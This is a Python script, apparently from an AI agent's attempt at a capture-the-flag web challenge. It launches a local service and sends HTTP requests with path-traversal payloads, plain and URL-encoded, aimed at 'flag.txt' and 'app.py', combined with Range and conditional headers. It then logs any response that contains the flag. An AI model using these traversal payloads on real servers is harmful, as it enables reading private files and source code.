#!/usr/bin/env python3
from __future__ import annotations

import re
import socket
import subprocess
import time
from pathlib import Path


ROOT = Path("/work")
SRC = ROOT / "solve" / "attempt-codex-02" / "src"
ATT = ROOT / "solve" / "attempt-codex-03"
OUT = ATT / "static_range_outputs"
LOG = ATT / "static_range_conditionals.log"


def recv_all(port: int, target: str, headers: list[str]) -> bytes:
    payload = (
        f"GET {target} HTTP/1.1\r\n"
        "Host: edge.local\r\n"
        "Accept: */*\r\n"
        + "\r\n".join(headers)
        + "\r\nConnection: close\r\n\r\n"
    ).encode("latin1")
    data = bytearray()
    with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
        s.settimeout(3)
        s.sendall(payload)
        try:
            while True:
                chunk = s.recv(65536)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
    return bytes(data)


def first(resp: bytes) -> str:
    return resp.split(b"\r\n", 1)[0].decode("latin1", "replace")


def h(resp: bytes, name: bytes) -> str:
    m = re.search(br"\r\n" + re.escape(name) + br":\s*([^\r\n]+)", resp, re.I)
    return m.group(1).decode("latin1", "replace") if m else ""


def main() -> int:
    OUT.mkdir(exist_ok=True)
    proc = subprocess.Popen(["./deploy/run-local.sh"], cwd=SRC, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    try:
        time.sleep(2)
        targets = [
            "/static/app.css",
            "/static/app.css/../app.py",
            "/static/app.css%2f..%2fapp.py",
            "/static/app.css/../../../../flag.txt",
            "/static/app.css%2f..%2f..%2f..%2f..%2fflag.txt",
            "/static/../flag.txt",
            "/static/%2e%2e/flag.txt",
        ]
        header_sets = [
            [],
            ["Range: bytes=0-31"],
            ["Range: bytes=-64"],
            ["Range: bytes=999999-1000000"],
            ["If-None-Match: *"],
            ["If-Modified-Since: Wed, 21 Oct 2015 07:28:00 GMT"],
            ["Range: bytes=0-31", "If-Range: Wed, 21 Oct 2015 07:28:00 GMT"],
        ]
        lines: list[str] = []
        idx = 0
        for target in targets:
            for hs in header_sets:
                for label, port in [("proxy", 8080), ("direct", 15081)]:
                    try:
                        resp = recv_all(port, target, hs)
                    except Exception as e:
                        resp = f"ERROR {type(e).__name__}: {e}".encode()
                    (OUT / f"{idx:03d}_{label}.bin").write_bytes(resp)
                    flaggy = any(x in resp for x in [b"R3CTF{", b"r3ctf{", b"FLAG", b"flag"])
                    lines.append(
                        f"{idx:03d} {label} target={target!r} headers={hs!r} first={first(resp)!r} "
                        f"range={h(resp,b'Content-Range')!r} len={h(resp,b'Content-Length')!r} flaggy={flaggy}"
                    )
                idx += 1
        LOG.write_text("\n".join(lines) + "\n")
        print(LOG.read_text())
        return 0
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()


if __name__ == "__main__":
    raise SystemExit(main())
